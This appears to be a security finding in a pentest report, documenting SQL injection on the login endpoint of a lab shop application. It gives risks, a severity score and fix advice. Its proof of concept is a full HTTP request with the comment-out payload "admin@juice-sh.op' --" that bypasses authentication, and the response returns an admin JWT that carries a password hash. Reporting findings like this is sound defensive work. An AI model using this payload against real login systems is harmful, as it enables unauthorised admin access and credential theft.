**name**
SQL Injection
**risks**
SQL injection attacks allow attackers to spoof identity, tamper with existing data, cause repudiation issues such as voiding transactions or changing balances, allow the complete disclosure of all data on the system,
destroy the data or make it otherwise unavailable, or become administrators of the database server.
**critScore**
10
**description**
The SQL Injection was successful due to improper input sanitization and lack of prepared statements in handling SQL queries.
The injected code altered the logical structure of the SQL command, thereby bypassing authentication and logging in as the administrator without needing the actual password.
**poc**
```request
POST /rest/user/login HTTP/1.1
Host: shop.com
Content-Length: 47
sec-ch-ua-platform: "Windows"
Accept-Language: ru-RU,ru;q=0.9
Accept: application/json, text/plain
Content-Type: application/json
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36
Origin: http://127.0.0.1:3000
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:3000/
Accept-Encoding: gzip, deflate, br
Cookie: language=en; welcomebanner_status=dismiss
Connection: keep-alive

{"email":"admin@juice-sh.op' --","password":""}
```

```response
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Feature-Policy: payment 'self'
X-Recruiting: /#/jobs
Content-Type: application/json; charset=utf-8
Content-Length: 799
ETag: W/"31f-RlVsJaLf+dMAEyWcW3AZNdncgf8"
Vary: Accept-Encoding
Date: Mon, 11 Aug 2025 12:12:01 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiIwMTkyMDIzYTdiYmQ3MzI1MDUxNmYwNjlkZjE4YjUwMCIsInJvbGUiOiJhZG1pbiIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHRBZG1pbi5wbmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjUtMDgtMTEgMTI6MDc6MjkuOTczICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjUtMDgtMTEgMTI6MDc6MjkuOTczICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImlhdCI6MTc1NDkxNDMyMn0.JMhQSfwGuFs7OnEaw1G6uRjF4wvZr6ipxddBcBSOYDT5cOdz39ktG9vhKXqr1bpO8Q2XeyohU0bmYQBWP1Kgt3bWdlOwqQzF5ggbc1UxVQBOMinHLvav-oiLY-657zbc-0vCCjN30Lz6QPW_25qJXedVChsuWWD3Po9-Aj8uNwY","bid":1,"umail":"admin@juice-sh.op"}}
```
**urlPath**
http://shop.com/rest/user/login
http://shop.com/rest/admin/login
**fix**
1. Stop writing dynamic queries with string concatenation or
2. Prevent malicious SQL input from being included in executed queries.
